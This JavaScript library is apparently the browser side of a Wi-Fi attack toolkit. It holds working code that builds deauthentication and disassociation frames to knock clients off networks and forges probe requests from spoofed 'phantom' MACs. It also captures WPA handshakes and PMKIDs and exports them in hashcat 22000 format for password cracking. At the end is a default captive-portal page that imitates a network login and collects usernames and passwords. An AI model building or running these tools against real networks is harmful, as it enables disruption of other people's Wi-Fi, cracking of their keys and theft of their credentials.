// wifi_lib.js — wire-accurate Wi-Fi helpers, ported byte-for-byte from the Rust
// reference (core/src/{monitor,pcap,ieee80211,handshake}.rs). Everything here is
// pure (no DOM), so the values match what the CLI produces:
//   • EVT_WIFI_FRAME layout (6-byte PHY prefix + bare 802.11 MAC frame)
//   • monitor filter param objects (MonitorFilter::to_json)
//   • the deauth management frame builder (ieee80211::deauth)
//   • the radiotap pcap writer (pcap.rs, LINKTYPE 127)
//   • EAPOL parsing + WPA 4-way / PMKID assembly + hashcat mode 22000 export
//
// EVT_WIFI_FRAME payload, determined from cli/src/{handshake.rs,main.rs}:
//   `hs.add_frame(p[0] as i8, p[1], &p[6..])` and
//   `pcap::write_radiotap_record(w, payload[0] as i8, payload[1], &payload[6..])`
//   => byte 0 = rssi (i8), byte 1 = channel (u8), bytes 2..6 = reserved PHY
//      metadata, bytes 6.. = the bare 802.11 MAC frame (FCS already stripped).

// ---------------- MAC helpers ----------------
export const BROADCAST = new Uint8Array([0xff, 0xff, 0xff, 0xff, 0xff, 0xff]);

export function parseMac(s) {
  const parts = (s || '').trim().split(/[:\-]/);
  if (parts.length !== 6) throw new Error(`MAC '${s}' needs 6 octets`);
  const mac = new Uint8Array(6);
  for (let i = 0; i < 6; i++) {
    const v = parseInt(parts[i], 16);
    if (Number.isNaN(v) || v < 0 || v > 255) throw new Error(`bad MAC octet '${parts[i]}'`);
    mac[i] = v;
  }
  return mac;
}
export function fmtMac(bytes, off = 0) {
  const out = [];
  for (let i = 0; i < 6; i++) out.push(bytes[off + i].toString(16).padStart(2, '0'));
  return out.join(':');
}
export function macHexLower(bytes) { return hexLower(bytes); }
export function macEq(a, b) {
  for (let i = 0; i < 6; i++) if (a[i] !== b[i]) return false;
  return true;
}
export function hexLower(bytes) {
  let s = '';
  for (const b of bytes) s += b.toString(16).padStart(2, '0');
  return s;
}

// ---------------- 802.11 frame types / subtypes (ieee80211.rs) ----------------
export const FrameType = { Mgmt: 0, Ctrl: 1, Data: 2, Ext: 3 };
export const frameTypeBit = (t) => 1 << t; // 1<<FC-type field

export const mgmtSubtype = {
  ASSOC_REQ: 0, ASSOC_RESP: 1, REASSOC_REQ: 2, REASSOC_RESP: 3,
  PROBE_REQ: 4, PROBE_RESP: 5, BEACON: 8, ATIM: 9,
  DISASSOC: 10, AUTH: 11, DEAUTH: 12, ACTION: 13,
};
export const MGMT_SUBTYPE_NAMES = {
  0: 'assoc-req', 1: 'assoc-resp', 2: 'reassoc-req', 3: 'reassoc-resp',
  4: 'probe-req', 5: 'probe-resp', 8: 'beacon', 9: 'atim',
  10: 'disassoc', 11: 'auth', 12: 'deauth', 13: 'action',
};
export const CTRL_SUBTYPE_NAMES = {
  8: 'bar', 9: 'ba', 10: 'ps-poll', 11: 'rts', 12: 'cts', 13: 'ack', 14: 'cf-end',
};
export const DATA_SUBTYPE_NAMES = {
  0: 'data', 4: 'null', 8: 'qos-data', 12: 'qos-null',
};
export const FRAME_TYPE_NAMES = ['mgmt', 'ctrl', 'data', 'ext'];

// ---------------- monitor filter presets (core/src/monitor.rs) ----------------
// These build the raw params object the device expects, exactly as
// MonitorFilter::to_json() serialises it (types/mgmt_subtypes/ctrl_subtypes/
// data_subtypes/subtype_block/protected/dedup always present; ethertype/addr/…
// only when set). device.wifiMonitorStart merges {channel} onto this.
const ALL_TYPES = frameTypeBit(FrameType.Mgmt) | frameTypeBit(FrameType.Ctrl) | frameTypeBit(FrameType.Data); // 7

function baseFilter(over = {}) {
  return {
    types: ALL_TYPES,
    mgmt_subtypes: 0,
    ctrl_subtypes: 0,
    data_subtypes: 0,
    subtype_block: false,
    protected: 0, // tristate: 0 = any, 1 = unprotected, 2 = protected
    dedup: false,
    ...over,
  };
}
function mgmtAllow(mask) {
  return baseFilter({ types: frameTypeBit(FrameType.Mgmt), mgmt_subtypes: mask });
}
export const FILTER_PRESETS = {
  all: () => baseFilter(),
  eapol: () => baseFilter({ types: frameTypeBit(FrameType.Data), ethertype: 0x888e }),
  deauth: () => mgmtAllow((1 << mgmtSubtype.DEAUTH) | (1 << mgmtSubtype.DISASSOC)),
  'probe-req': () => mgmtAllow(1 << mgmtSubtype.PROBE_REQ),
  beacons: () => mgmtAllow(1 << mgmtSubtype.BEACON),
  'no-beacons': () => baseFilter({
    types: frameTypeBit(FrameType.Mgmt) | frameTypeBit(FrameType.Data),
    mgmt_subtypes: 1 << mgmtSubtype.BEACON,
    subtype_block: true,
  }),
};

// ---------------- parse an 802.11 MAC header (ieee80211::parse_frame) ----------
export function parseFrame(f) {
  if (f.length < 24) return null;
  const subtype = (f[0] >> 4) & 0xf;
  const ftype = (f[0] >> 2) & 0x3;
  const qos = ftype === FrameType.Data && (subtype & 0x8) !== 0;
  const order = (f[1] & 0x80) !== 0;
  const hdr = 24 + (qos ? 2 : 0) + (qos && order ? 4 : 0);
  const toDs = (f[1] & 0x01) !== 0;
  const fromDs = (f[1] & 0x02) !== 0;
  const protectedBit = (f[1] & 0x40) !== 0;
  const addr1 = f.subarray(4, 10);
  const addr2 = f.subarray(10, 16);
  const addr3 = f.subarray(16, 22);
  let bssid;
  if (!toDs && !fromDs) bssid = addr3;
  else if (!toDs && fromDs) bssid = addr2;
  else if (toDs && !fromDs) bssid = addr1;
  else bssid = addr3;
  const station = fromDs ? addr1 : addr2;
  return {
    ftype, subtype, toDs, fromDs, protected: protectedBit,
    addr1, addr2, addr3, bssid, station,
    body: f.subarray(Math.min(hdr, f.length)),
    length: f.length,
  };
}

// Extract the SSID from a parsed management frame's tagged IEs.
//   • Beacon (8) and Probe-Resp (5) bodies begin with 12 FIXED bytes
//     (timestamp 8 + beacon-interval 2 + capability 2) BEFORE the tagged IEs —
//     the IE walk must start at offset 12 or it misreads the fixed fields as
//     bogus id/len pairs (that's what produced garbage "evil-twin" SSIDs).
//   • Probe-Req (4) bodies have no fixed fields — IEs start at offset 0.
// Returns: the SSID string, '' for a wildcard (SSID element present, length 0),
// null if the SSID element is present but not clean ASCII, or undefined if the
// SSID element is absent entirely.
export function ssidFromFrame(fr) {
  const b = fr.body;
  let i = (fr.subtype === mgmtSubtype.BEACON || fr.subtype === mgmtSubtype.PROBE_RESP) ? 12 : 0;
  while (i + 2 <= b.length) {
    const id = b[i], len = b[i + 1];
    if (i + 2 + len > b.length) break;
    if (id === 0) {
      if (len === 0) return '';
      let s = '';
      for (const c of b.subarray(i + 2, i + 2 + len)) {
        if (c < 32 || c > 126) return null; // non-printable → not a usable SSID
        s += String.fromCharCode(c);
      }
      return s;
    }
    i += 2 + len;
  }
  return undefined;
}

// ---------------- IE + management-frame builders (ieee80211.rs) ---------------
function pushU16le(arr, v) { arr.push(v & 0xff, (v >> 8) & 0xff); }
function seqCtrlLe(seq) { const v = (seq & 0x0fff) << 4; return [v & 0xff, (v >> 8) & 0xff]; }

function ieSsid(ssid) { return { id: 0, data: [...new TextEncoder().encode(ssid)] }; }
function ieSupportedRates() { return { id: 1, data: [0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c] }; }
function ieDsParam(channel) { return { id: 3, data: [channel & 0xff] }; }
function encodeIes(ies, out) {
  for (const ie of ies) { out.push(ie.id, ie.data.length); for (const b of ie.data) out.push(b); }
}

// Deauth from `ap` aimed at `station` (BROADCAST hits all clients).
// Ported from ieee80211::deauth -> mgmt(station, ap, ap, Deauth{reason}).
// Wire layout (26 bytes, no FCS): c0 00 | dur(2) | addr1=station | addr2=ap |
// addr3=ap(bssid) | seqctrl(2) | reason(2 le).
export function buildDeauth(ap, station, reason = 7, seq = 0) {
  return buildMgmtReason(mgmtSubtype.DEAUTH, ap, station, reason, seq);
}
export function buildDisassoc(ap, station, reason = 7, seq = 0) {
  return buildMgmtReason(mgmtSubtype.DISASSOC, ap, station, reason, seq);
}
function buildMgmtReason(subtype, ap, station, reason, seq) {
  const f = [];
  f.push(subtype << 4); // FC0: version 0, type 00 (mgmt), subtype
  f.push(0x00);         // FC1: flags
  pushU16le(f, 0);      // duration
  for (let i = 0; i < 6; i++) f.push(station[i]); // addr1 = receiver
  for (let i = 0; i < 6; i++) f.push(ap[i]);      // addr2 = source
  for (let i = 0; i < 6; i++) f.push(ap[i]);      // addr3 = bssid
  const sc = seqCtrlLe(seq); f.push(sc[0], sc[1]);
  pushU16le(f, reason);
  return new Uint8Array(f);
}

// Beacon advertising `ssid` on `channel`, sourced from `bssid` — ported from
// ieee80211::beacon, used to synthesise the ESSID record in a handshake pcap.
export function buildBeacon(bssid, ssid, channel) {
  const f = [];
  f.push(mgmtSubtype.BEACON << 4); // 0x80
  f.push(0x00);
  pushU16le(f, 0); // duration
  for (let i = 0; i < 6; i++) f.push(BROADCAST[i]); // addr1
  for (let i = 0; i < 6; i++) f.push(bssid[i]);     // addr2
  for (let i = 0; i < 6; i++) f.push(bssid[i]);     // addr3
  const sc = seqCtrlLe(0); f.push(sc[0], sc[1]);
  for (let i = 0; i < 8; i++) f.push(0); // timestamp (ignored on injection)
  pushU16le(f, 100);    // beacon interval
  pushU16le(f, 0x0021); // capability: ESS + short preamble
  encodeIes([ieSsid(ssid), ieSupportedRates(), ieDsParam(channel)], f);
  return new Uint8Array(f);
}

// Probe request from client `src` (broadcast wildcard SSID by default) — the
// frame a phone/laptop emits while scanning for networks. Injecting these with
// spoofed source MACs is how we forge phantom Wi-Fi clients.
// Layout: 40 00 | dur(2) | addr1=broadcast(dest) | addr2=src | addr3=broadcast
// (bssid) | seqctrl(2) | IEs: SSID, supported rates.
export function buildProbeReq(src, ssid = '', seq = 0) {
  const f = [];
  f.push(mgmtSubtype.PROBE_REQ << 4); // 0x40
  f.push(0x00);
  pushU16le(f, 0);
  for (let i = 0; i < 6; i++) f.push(BROADCAST[i]); // addr1 = dest (broadcast)
  for (let i = 0; i < 6; i++) f.push(src[i]);        // addr2 = source (the client)
  for (let i = 0; i < 6; i++) f.push(BROADCAST[i]); // addr3 = bssid (broadcast)
  const sc = seqCtrlLe(seq); f.push(sc[0], sc[1]);
  encodeIes([ieSsid(ssid), ieSupportedRates()], f);
  return new Uint8Array(f);
}

// The OUI (vendor half, first 3 octets) of a 6-byte MAC.
export function ouiOf(mac6) { return mac6.subarray(0, 3); }

// A phantom MAC: keep a REAL observed OUI (so it looks like a genuine vendor's
// device) but randomize the device half (last 3 octets) → a plausible device
// that never existed. This is the primary chaff primitive.
export function scrambleMac(oui3) {
  const m = new Uint8Array(6);
  m[0] = oui3[0]; m[1] = oui3[1]; m[2] = oui3[2];
  m[3] = (Math.random() * 256) | 0;
  m[4] = (Math.random() * 256) | 0;
  m[5] = (Math.random() * 256) | 0;
  return m;
}

// ---------------- radiotap pcap writer (core/src/pcap.rs) ---------------------
export const LINKTYPE_IEEE802_11 = 105;
export const LINKTYPE_IEEE802_11_RADIOTAP = 127;

// 15-byte radiotap header: Flags | Channel | dBm antenna signal (present=0x2A).
export function radiotapHeader(rssi, channel) {
  const freq = channel === 14 ? 2484 : 2407 + channel * 5;
  const h = new Uint8Array(15);
  const dv = new DataView(h.buffer);
  // h[0]=version 0, h[1]=pad 0
  dv.setUint16(2, 15, true);            // header length
  dv.setUint32(4, 0x0000002a, true);    // present: Flags(1<<1)|Channel(1<<3)|dBm signal(1<<5)
  h[8] = 0x00;                          // Flags: FCS not present
  // h[9] = pad for 2-byte Channel alignment
  dv.setUint16(10, freq, true);         // channel frequency (MHz)
  dv.setUint16(12, 0x0080, true);       // channel flags: 2 GHz
  h[14] = rssi & 0xff;                  // dBm antenna signal (i8 two's complement)
  return h;
}

// Incremental pcap builder. Global header once, then one record per frame,
// each stamped with the host wall-clock (matching pcap::write_record).
export class PcapWriter {
  constructor(linktype = LINKTYPE_IEEE802_11_RADIOTAP) {
    this.linktype = linktype;
    this.chunks = [];
    const gh = new Uint8Array(24);
    const dv = new DataView(gh.buffer);
    dv.setUint32(0, 0xa1b2c3d4, true); // magic (microsecond, little-endian)
    dv.setUint16(4, 2, true);          // version major
    dv.setUint16(6, 4, true);          // version minor
    dv.setInt32(8, 0, true);           // thiszone
    dv.setUint32(12, 0, true);         // sigfigs
    dv.setUint32(16, 65535, true);     // snaplen
    dv.setUint32(20, linktype, true);  // network
    this.chunks.push(gh);
  }
  _record(frame) {
    const now = Date.now();
    const rec = new Uint8Array(16 + frame.length);
    const dv = new DataView(rec.buffer);
    dv.setUint32(0, Math.floor(now / 1000), true);       // ts_sec
    dv.setUint32(4, (now % 1000) * 1000, true);          // ts_usec
    dv.setUint32(8, frame.length, true);                 // incl_len
    dv.setUint32(12, frame.length, true);                // orig_len
    rec.set(frame, 16);
    this.chunks.push(rec);
  }
  // Write a bare frame prefixed with a radiotap header (LINKTYPE 127).
  writeRadiotap(rssi, channel, frame) {
    const buf = new Uint8Array(15 + frame.length);
    buf.set(radiotapHeader(rssi, channel), 0);
    buf.set(frame, 15);
    this._record(buf);
  }
  // Write a bare 802.11 MAC frame with no radiotap header (LINKTYPE 105).
  writeRaw(frame) { this._record(frame); }
  toBlob() { return new Blob(this.chunks, { type: 'application/vnd.tcpdump.pcap' }); }
}

// ---------------- EAPOL / WPA handshake (core/src/handshake.rs) ---------------
export const KI_PAIRWISE = 1 << 3;
export const KI_INSTALL = 1 << 6;
export const KI_ACK = 1 << 7;
export const KI_MIC = 1 << 8;
export const KI_SECURE = 1 << 9;

const LLC_SNAP = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00];
const ETHERTYPE_EAPOL = 0x888e;

// Parse a captured 802.11 frame as an EAPOL-Key, or null if it isn't one.
export function parseEapol(f) {
  const frame = parseFrame(f);
  if (!frame || frame.ftype !== FrameType.Data) return null;
  const b = frame.body;
  if (b.length < 8) return null;
  for (let i = 0; i < 6; i++) if (b[i] !== LLC_SNAP[i]) return null;
  if (((b[6] << 8) | b[7]) !== ETHERTYPE_EAPOL) return null;
  const e = b.subarray(8);
  if (e.length < 99 || e[1] !== 3) return null; // not an EAPOL-Key PDU (type 3)
  const kdLen = (e[97] << 8) | e[98];
  return {
    bssid: Uint8Array.from(frame.bssid),
    station: Uint8Array.from(frame.station),
    keyInfo: (e[5] << 8) | e[6],
    nonce: Uint8Array.from(e.subarray(17, 49)),
    mic: Uint8Array.from(e.subarray(81, 97)),
    keyData: Uint8Array.from(e.subarray(99, 99 + kdLen)),
    eapol: Uint8Array.from(e),
  };
}

// The 4-way message number (1-4) from the key_info bits, if it is one.
export function messageNumber(ki) {
  if ((ki & KI_PAIRWISE) === 0) return null;
  const ack = (ki & KI_ACK) !== 0, mic = (ki & KI_MIC) !== 0;
  const install = (ki & KI_INSTALL) !== 0, secure = (ki & KI_SECURE) !== 0;
  if (ack && !mic) return 1;
  if (!ack && mic && !install && !secure) return 2;
  if (ack && mic && install) return 3;
  if (!ack && mic && !install && secure) return 4;
  return null;
}

// The PMKID from an M1's key-data KDEs (OUI 00:0F:AC, type 4), if present.
export function pmkidFromKeyData(kd) {
  let i = 0;
  while (i + 2 <= kd.length) {
    const len = kd[i + 1];
    if (i + 2 + len > kd.length) return null;
    const body = kd.subarray(i + 2, i + 2 + len);
    if (kd[i] === 0xdd && len >= 20 && body[0] === 0x00 && body[1] === 0x0f && body[2] === 0xac && body[3] === 0x04) {
      return Uint8Array.from(body.subarray(4, 20));
    }
    i += 2 + len;
  }
  return null;
}

const isZeroNonce = (n) => n.every((b) => b === 0);

// Single-target capture session: M1-M4 and/or a PMKID for one AP.
export class Handshake {
  constructor(bssid, ssid, channel) {
    this.bssid = Uint8Array.from(bssid);
    this.ssid = ssid;
    this.channel = channel;
    this.apRssi = 0;
    this.station = null;
    this.pmkid = null;
    this.msgs = [null, null, null, null]; // {rssi, channel, frame, view}
  }

  // Fold in a captured frame; true if it advanced the session.
  addFrame(rssi, channel, frame) {
    const view = parseEapol(frame);
    if (!view) return false;
    if (!macEq(view.bssid, this.bssid)) return false;
    const msg = messageNumber(view.keyInfo);
    if (msg == null) return false;
    if (msg === 1) {
      this.station = view.station; // fresh M1 (re)locks the client
      const p = pmkidFromKeyData(view.keyData);
      if (p) this.pmkid = p;
      this.msgs[1] = null; this.msgs[2] = null; this.msgs[3] = null;
    } else if (this.station == null && msg === 3) {
      this.station = view.station; // late join: M3 bootstraps the lock
    } else if (this.station == null || !macEq(this.station, view.station)) {
      return false; // other clients' M2-M4 don't count
    }
    if (msg === 1 || msg === 3) this.apRssi = rssi; // M1/M3 are AP-sourced
    this.msgs[msg - 1] = { rssi, channel, frame: Uint8Array.from(frame), view };
    return true;
  }

  crackable() {
    return this.pmkid != null || (this._anonceMsg() != null && this._supplicantMsg() != null);
  }
  // [msg, fromM3]
  _anonceMsg() {
    if (this.msgs[0]) return [this.msgs[0], false];
    if (this.msgs[2]) return [this.msgs[2], true];
    return null;
  }
  // [msg, fromM4]
  _supplicantMsg() {
    if (this.msgs[1]) return [this.msgs[1], false];
    if (this.msgs[3] && !isZeroNonce(this.msgs[3].view.nonce)) return [this.msgs[3], true];
    return null;
  }

  // Radiotap pcap: a synth beacon (for the ESSID) then captured frames.
  toPcap() {
    const w = new PcapWriter(LINKTYPE_IEEE802_11_RADIOTAP);
    w.writeRadiotap(this.apRssi, this.channel, buildBeacon(this.bssid, this.ssid, this.channel));
    for (const m of this.msgs) if (m) w.writeRadiotap(m.rssi, m.channel, m.frame);
    return w.toBlob();
  }

  // hashcat mode 22000 lines: a PMKID line and/or a 4-way line, if crackable.
  //   TYPE=01: WPA*01*<pmkid>*<ap>*<sta>*<essid>***
  //   TYPE=02: WPA*02*<mic>*<ap>*<sta>*<essid>*<anonce>*<eapol>*<mp>
  toHc22000() {
    const lines = [];
    const ap = hexLower(this.bssid);
    const essid = hexLower(new TextEncoder().encode(this.ssid));
    if (this.pmkid && this.station) {
      lines.push(`WPA*01*${hexLower(this.pmkid)}*${ap}*${hexLower(this.station)}*${essid}***`);
    }
    const an = this._anonceMsg();
    const sm = this._supplicantMsg();
    if (an && sm) {
      const [am, fromM3] = an;
      const [supp, fromM4] = sm;
      // messagepair (ANonce src, EAPOL src): M12E2=00 M32E2=02 M14E4=01 M34E4=05
      const mp = !fromM3 && !fromM4 ? '00' : fromM3 && !fromM4 ? '02' : !fromM3 && fromM4 ? '01' : '05';
      lines.push([
        'WPA', '02',
        hexLower(supp.view.mic),
        ap,
        hexLower(supp.view.station),
        essid,
        hexLower(am.view.nonce),
        hexLower(eapolMicZeroed(supp.view.eapol)),
        mp,
      ].join('*'));
    }
    return lines;
  }
}

// The EAPOL PDU with its 16-byte MIC field zeroed, as mode 22000 requires.
function eapolMicZeroed(eapol) {
  const e = Uint8Array.from(eapol);
  if (e.length >= 97) e.fill(0, 81, 97);
  return e;
}

// ---------------- captive-portal default template ----------------------------
export const DEFAULT_PORTAL_HTML = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Network Login</title>
  <style>
    body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#0b1220;color:#e6edf5;
      display:grid;place-items:center;min-height:100vh;margin:0}
    .card{background:#131c2e;border:1px solid #23304a;border-radius:14px;padding:28px;max-width:340px;width:90%}
    h1{font-size:19px;margin:0 0 6px}p{color:#93a3bd;font-size:13px;margin:0 0 18px}
    label{display:block;font-size:12px;color:#93a3bd;margin:12px 0 5px}
    input{width:100%;box-sizing:border-box;padding:11px;border-radius:8px;border:1px solid #2b3a58;
      background:#0b1220;color:#e6edf5;font-size:14px}
    button{width:100%;margin-top:18px;padding:12px;border:0;border-radius:8px;
      background:#2f81f7;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
  </style>
</head>
<body>
  <form class="card" method="POST" action="/login">
    <h1>Sign in to continue</h1>
    <p>Authentication is required to access the internet on this network.</p>
    <label>Email or username</label>
    <input name="username" type="text" autocomplete="username" required>
    <label>Password</label>
    <input name="password" type="password" autocomplete="current-password" required>
    <button type="submit">Connect</button>
  </form>
</body>
</html>`;
